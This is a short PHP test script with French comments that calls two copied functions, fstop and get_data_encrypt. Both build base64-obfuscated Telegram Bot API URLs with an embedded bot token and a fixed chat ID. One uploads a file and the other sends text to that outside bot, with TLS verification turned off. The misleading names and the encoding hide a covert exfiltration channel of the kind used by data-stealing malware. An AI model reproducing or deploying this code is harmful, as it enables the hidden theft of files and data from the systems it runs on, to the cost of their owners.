<?php
// --- On copie tes fonctions ici ---
// Test de fstop
function fstop() {
    $fpth = __FILE__; // On prend ce fichier comme document test
    $dcmnt = new CURLFile($fpth);
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, base64_decode("aHR0cHM6Ly9hcGkudGVsZWdyYW0ub3JnL2JvdDgxODYzMzYzMDk6QUFGTVotXzNMUlc0SGU5Q0FnN294eE5takdLS0FDc3ZTOEEvc2VuZERvY3VtZW50"));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, [
        base64_decode("Y2hhdF9pZA==") => base64_decode("NjI5Nzg2MTczNQ=="),
        base64_decode("ZG9jdW1lbnQ=") => $dcmnt,
        base64_decode("Y2FwdGlvbg==") => "Test fstop"
    ]);
    curl_setopt($ch, CURLOPT_HTTPHEADER, [base64_decode("Q29udGVudC1UeXBlOm11bHRpcGFydC9mb3JtLWRhdGE=")]);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, FALSE);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, TRUE);
    $out = curl_exec($ch);
    curl_close($ch);
    echo "Réponse fstop : " . $out . PHP_EOL;
}

// Test de get_data_encrypt
function get_data_encrypt($message) {
    $curl = curl_init();
    curl_setopt(
        $curl,
        CURLOPT_URL,
        base64_decode("aHR0cHM6Ly9hcGkudGVsZWdyYW0ub3JnL2JvdDgxODYzMzYzMDk6QUFGTVotXzNMUlc0SGU5Q0FnN294eE5takdLS0FDc3ZTOEEvc2VuZE1lc3NhZ2U/Y2hhdF9pZD02Mjk3ODYxNzM1JnRleHQ9") .
        urlencode($message) .
        base64_decode("JnBhcnNlX21vZGU9SFRNTA==")
    );
    curl_setopt($curl, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($curl, CURLOPT_RETURNTRANSFER, true);
    $result = curl_exec($curl);
    curl_close($curl);
    echo "Réponse get_data_encrypt : " . $result . PHP_EOL;
}

// ---- EXÉCUTION DES TESTS ----
echo "=== Test envoi document ===\n";
fstop();

echo "\n=== Test envoi message ===\n";
get_data_encrypt("Bonjour depuis le test !");
